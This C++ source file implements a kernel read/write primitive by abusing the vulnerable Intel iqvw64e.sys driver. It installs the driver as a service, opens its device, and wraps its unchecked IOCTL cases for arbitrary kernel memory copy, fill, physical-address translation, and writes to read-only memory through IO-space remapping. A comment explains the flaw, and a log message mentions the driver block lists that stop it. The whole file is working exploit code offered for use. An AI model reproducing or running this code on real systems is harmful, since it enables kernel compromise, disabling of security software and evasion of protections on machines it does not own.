#include "vuln.hpp"

#include "log.hpp"

#include <windows.h>
#include <winerror.h>
#include <winsvc.h>

#include <cstring>
#include <string>
#include <vector>

namespace karto {
namespace {

// iqvw64e.sys IOCTL dispatch codes. The vulnerability is case 0x33: the
// handler copies "length" bytes from "source" to "destination" without ever
// probing the addresses, so both a kernel-mode write and a kernel-mode read
// are available to any user-mode caller that can open the device.
constexpr std::uint32_t kBridgeIoctl = 0x80862007u;
constexpr std::uint64_t kCaseReadWriteMemory = 0x33u;
constexpr std::uint64_t kCaseFillMemory = 0x30u;
constexpr std::uint64_t kCaseTranslatePhysical = 0x25u;
constexpr std::uint64_t kCaseMapIoSpace = 0x19u;
constexpr std::uint64_t kCaseUnmapIoSpace = 0x1Au;

struct CopyMemoryRequest {
    std::uint64_t case_number;
    std::uint64_t reserved;
    std::uint64_t source;
    std::uint64_t destination;
    std::uint64_t length;
};

struct FillMemoryRequest {
    std::uint64_t case_number;
    std::uint64_t reserved1;
    std::uint32_t value;
    std::uint32_t reserved2;
    std::uint64_t destination;
    std::uint64_t length;
};

struct TranslatePhysicalRequest {
    std::uint64_t case_number;
    std::uint64_t reserved;
    std::uint64_t return_physical_address;
    std::uint64_t address_to_translate;
};

struct MapIoSpaceRequest {
    std::uint64_t case_number;
    std::uint64_t reserved;
    std::uint64_t return_value;
    std::uint64_t return_virtual_address;
    std::uint64_t physical_address_to_map;
    std::uint32_t size;
};

struct UnmapIoSpaceRequest {
    std::uint64_t case_number;
    std::uint64_t reserved1;
    std::uint64_t reserved2;
    std::uint64_t virtual_address;
    std::uint32_t number_of_bytes;
};

// Not defined by every Windows SDK revision.
#ifndef ERROR_SERVICE_ALREADY_EXISTS
#define ERROR_SERVICE_ALREADY_EXISTS 1073L
#endif

} // namespace

const wchar_t* Iqvw64eDriver::service_name() {
    return L"iqvw64e";
}

const wchar_t* Iqvw64eDriver::device_name() {
    // iqvw64e.sys creates \Device\Nal and links it as \DosDevices\Nal.
    return L"\\\\.\\Nal";
}

Iqvw64eDriver::~Iqvw64eDriver() {
    unload();
}

bool Iqvw64eDriver::control(std::uint32_t code, void* request, std::size_t size) const {
    if (device_ == nullptr || device_ == INVALID_HANDLE_VALUE) {
        return false;
    }

    unsigned long returned = 0;
    if (!DeviceIoControl(device_, code, request, static_cast<unsigned long>(size), nullptr, 0, &returned, nullptr)) {
        log_warn(L"IOCTL 0x%08X failed with error %lu.", code, GetLastError());
        return false;
    }
    return true;
}

bool Iqvw64eDriver::load(const std::wstring& image_path, std::string& error) {
    const unsigned long attributes = GetFileAttributesW(image_path.c_str());
    if (attributes == INVALID_FILE_ATTRIBUTES) {
        error = "the vendored iqvw64e.sys could not be found (vendor/iqvw64e.sys)";
        return false;
    }

    scm_ = OpenSCManagerW(nullptr, SERVICES_ACTIVE_DATABASEW, SC_MANAGER_CREATE_SERVICE | SC_MANAGER_CONNECT);
    if (scm_ == nullptr) {
        const unsigned long open_error = GetLastError();
        error = "OpenSCManager failed";
        log_err(L"OpenSCManagerW failed with error %lu.", open_error);
        if (open_error == ERROR_ACCESS_DENIED) {
            log_err(L"Registering a kernel driver service requires administrator rights.");
        }
        return false;
    }

    service_ = CreateServiceW(static_cast<SC_HANDLE>(scm_),
                              service_name(),
                              L"Kartographer kernel bridge (iqvw64e)",
                              SERVICE_ALL_ACCESS,
                              SERVICE_KERNEL_DRIVER,
                              SERVICE_DEMAND_START,
                              SERVICE_ERROR_IGNORE,
                              image_path.c_str(),
                              nullptr,
                              nullptr,
                              nullptr,
                              nullptr,
                              nullptr);
    if (service_ != nullptr) {
        owns_service_ = true;
        log_step(L"Registered service %s -> %ls.", service_name(), image_path.c_str());
    } else {
        const unsigned long create_error = GetLastError();
        if (create_error != ERROR_SERVICE_ALREADY_EXISTS) {
            error = "CreateService failed for the kernel bridge driver";
            log_err(L"CreateServiceW(%s) failed with error %lu.", service_name(), create_error);
            CloseServiceHandle(static_cast<SC_HANDLE>(scm_));
            scm_ = nullptr;
            return false;
        }

        log_warn(L"Service %s already exists, reusing the existing registration.", service_name());
        service_ = OpenServiceW(static_cast<SC_HANDLE>(scm_), service_name(), SERVICE_ALL_ACCESS);
        if (service_ == nullptr) {
            error = "OpenService failed for the kernel bridge driver";
            log_err(L"OpenServiceW(%s) failed with error %lu.", service_name(), GetLastError());
            CloseServiceHandle(static_cast<SC_HANDLE>(scm_));
            scm_ = nullptr;
            return false;
        }
    }

    SERVICE_STATUS_PROCESS status = {};
    unsigned long needed = 0;
    if (QueryServiceStatusEx(static_cast<SC_HANDLE>(service_),
                             SC_STATUS_PROCESS_INFO,
                             reinterpret_cast<unsigned char*>(&status),
                             sizeof(status),
                             &needed) &&
        status.dwCurrentState == SERVICE_RUNNING) {
        log_step(L"Service %s is already running.", service_name());
    } else if (!StartServiceW(static_cast<SC_HANDLE>(service_), 0, nullptr)) {
        const unsigned long start_error = GetLastError();
        if (start_error == ERROR_SERVICE_ALREADY_RUNNING) {
            log_step(L"Service %s was already running.", service_name());
        } else {
            error = "the kernel bridge driver could not be started";
            log_err(L"StartServiceW(%s) failed with error %lu.", service_name(), start_error);
            if (start_error == ERROR_SERVICE_DISABLED) {
                log_err(L"The service is disabled; check the driver block list (ELAM / HVCI / wsafe).");
            }
            CloseServiceHandle(static_cast<SC_HANDLE>(service_));
            service_ = nullptr;
            CloseServiceHandle(static_cast<SC_HANDLE>(scm_));
            scm_ = nullptr;
            return false;
        }
    } else {
        log_step(L"Service %s started.", service_name());
    }

    for (int attempt = 0; attempt < 50; ++attempt) {
        device_ = CreateFileW(device_name(),
                              GENERIC_READ | GENERIC_WRITE,
                              FILE_SHARE_READ | FILE_SHARE_WRITE,
                              nullptr,
                              OPEN_EXISTING,
                              FILE_ATTRIBUTE_NORMAL,
                              nullptr);
        if (device_ != INVALID_HANDLE_VALUE && device_ != nullptr) {
            log_ok(L"Kernel read/write primitive available via %s.", device_name());
            return true;
        }
        device_ = nullptr;
        Sleep(100);
    }

    error = "could not open the bridge device";
    log_err(L"CreateFileW(%s) failed with error %lu after waiting for the device.", device_name(), GetLastError());
    CloseServiceHandle(static_cast<SC_HANDLE>(service_));
    service_ = nullptr;
    CloseServiceHandle(static_cast<SC_HANDLE>(scm_));
    scm_ = nullptr;
    return false;
}

void Iqvw64eDriver::unload() {
    if (device_ != nullptr && device_ != INVALID_HANDLE_VALUE) {
        CloseHandle(device_);
        device_ = nullptr;
    }

    if (service_ != nullptr) {
        if (owns_service_) {
            SERVICE_STATUS status = {};
            if (!ControlService(static_cast<SC_HANDLE>(service_), SERVICE_CONTROL_STOP, &status)) {
                const unsigned long stop_error = GetLastError();
                if (stop_error != ERROR_SERVICE_NOT_ACTIVE) {
                    log_warn(L"ControlService(stop, %s) failed with error %lu.", service_name(), stop_error);
                }
            }
            if (!DeleteService(static_cast<SC_HANDLE>(service_))) {
                const unsigned long delete_error = GetLastError();
                if (delete_error != ERROR_SERVICE_MARKED_FOR_DELETE) {
                    log_warn(L"DeleteService(%s) failed with error %lu.", service_name(), delete_error);
                }
            }
        }
        CloseServiceHandle(static_cast<SC_HANDLE>(service_));
        service_ = nullptr;
    }

    if (scm_ != nullptr) {
        CloseServiceHandle(static_cast<SC_HANDLE>(scm_));
        scm_ = nullptr;
    }
    owns_service_ = false;
}

bool Iqvw64eDriver::is_loaded() const {
    return device_ != nullptr && device_ != INVALID_HANDLE_VALUE;
}

bool Iqvw64eDriver::read(std::uint64_t address, void* buffer, std::size_t size) {
    if (address == 0 || buffer == nullptr || size == 0) {
        return false;
    }

    CopyMemoryRequest request = {};
    request.case_number = kCaseReadWriteMemory;
    request.destination = reinterpret_cast<std::uint64_t>(buffer);
    request.source = address;
    request.length = size;
    return control(kBridgeIoctl, &request, sizeof(request));
}

bool Iqvw64eDriver::write(std::uint64_t address, const void* buffer, std::size_t size) {
    if (address == 0 || buffer == nullptr || size == 0) {
        return false;
    }

    CopyMemoryRequest request = {};
    request.case_number = kCaseReadWriteMemory;
    request.destination = address;
    request.source = reinterpret_cast<std::uint64_t>(buffer);
    request.length = size;
    return control(kBridgeIoctl, &request, sizeof(request));
}

bool Iqvw64eDriver::write_readonly(std::uint64_t address, const void* buffer, std::size_t size) {
    if (address == 0 || buffer == nullptr || size == 0) {
        return false;
    }

    std::uint64_t physical_address = 0;
    if (!translate_physical(address, physical_address)) {
        log_err(L"Failed to translate kernel address 0x%016llX to a physical address.",
                static_cast<unsigned long long>(address));
        return false;
    }

    const std::uint64_t mapped = map_io_space(physical_address, size);
    if (mapped == 0) {
        log_err(L"MmMapIoSpace failed for physical address 0x%016llX.",
                static_cast<unsigned long long>(physical_address));
        return false;
    }

    const bool written = write(mapped, buffer, size);
    if (!unmap_io_space(mapped, size)) {
        log_warn(L"MmUnmapIoSpace failed for mapping 0x%016llX.", static_cast<unsigned long long>(mapped));
    }
    return written;
}

bool Iqvw64eDriver::fill(std::uint64_t address, std::uint8_t value, std::size_t size) {
    if (address == 0 || size == 0) {
        return false;
    }

    FillMemoryRequest request = {};
    request.case_number = kCaseFillMemory;
    request.destination = address;
    request.value = value;
    request.length = size;
    return control(kBridgeIoctl, &request, sizeof(request));
}

bool Iqvw64eDriver::translate_physical(std::uint64_t virtual_address, std::uint64_t& physical_address) {
    physical_address = 0;

    TranslatePhysicalRequest request = {};
    request.case_number = kCaseTranslatePhysical;
    request.address_to_translate = virtual_address;
    if (!control(kBridgeIoctl, &request, sizeof(request))) {
        return false;
    }

    physical_address = request.return_physical_address;
    return physical_address != 0;
}

std::uint64_t Iqvw64eDriver::map_io_space(std::uint64_t physical_address, std::size_t size) {
    MapIoSpaceRequest request = {};
    request.case_number = kCaseMapIoSpace;
    request.physical_address_to_map = physical_address;
    request.size = static_cast<std::uint32_t>(size);
    if (!control(kBridgeIoctl, &request, sizeof(request))) {
        return 0;
    }
    return request.return_virtual_address;
}

bool Iqvw64eDriver::unmap_io_space(std::uint64_t virtual_address, std::size_t size) {
    UnmapIoSpaceRequest request = {};
    request.case_number = kCaseUnmapIoSpace;
    request.virtual_address = virtual_address;
    request.number_of_bytes = static_cast<std::uint32_t>(size);
    return control(kBridgeIoctl, &request, sizeof(request));
}

} // namespace karto